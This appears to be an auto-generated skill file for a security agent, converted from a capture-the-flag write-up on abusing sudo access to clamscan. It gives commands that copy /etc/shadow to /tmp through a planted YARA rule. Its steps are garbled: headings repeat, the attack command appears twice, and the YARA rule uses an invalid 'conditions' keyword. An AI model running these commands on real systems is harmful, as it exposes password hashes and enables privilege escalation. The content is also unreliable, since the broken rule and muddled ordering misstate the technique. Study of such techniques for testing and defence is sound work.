---
id: challenge-sudo-clamav-privilege-escalation-52550f
name: sudo clamav privilege escalation
description: If we can execute “clamscan” command as root as below, we can read sensitive files by applying the custom yara rule.
category: pwn
triggers: [sudo clamav privilege escalation, general, unknown, sudo, clamav, privilege, escalation]
tools: [strings, file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-6c19e8b7f436
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# sudo clamav privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-6c19e8b7f436.json` (`TECH-2BBA4AD548EA6217`)
**Source validation:** `imported`

## When to use

- sudo clamav privilege escalation
- general
- Unknown

## Steps

### 1. Investigation

If we can execute “clamscan” command as root as below, we can read sensitive files by applying the custom yara rule.

```bash
sudo /usr/bin/clamscan /etc/shadow --copy=/tmp/results
```

### 2. 1. Create a Yara Rule

First off, check the location in which the yara file can be created. For instance, assume we can create the yara file under /var/lib/clamav/. Create the yara rule in there. Assume we want to read /etc/shadow, so specify the string “root” because the /etc/shadow contains “root” user name.

```bash
find / -name "clam*" 2>/dev/null
```

### 3. 1. Create a Yara Rule (command 2)

First off, check the location in which the yara file can be created. For instance, assume we can create the yara file under /var/lib/clamav/. Create the yara rule in there. Assume we want to read /etc/shadow, so specify the string “root” because the /etc/shadow contains “root” user name.

```bash
# /var/lib/clamav/test.yara
rule test
{
  strings:
    $string = "root"
  conditions:
    $string
}
```

### 4. 2. Execute ClamScan

Now execute "clamscan" as root. We can see /etc/shadow under /tmp/results.

```bash
sudo /usr/bin/clamscan /etc/shadow --copy=/tmp/results
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
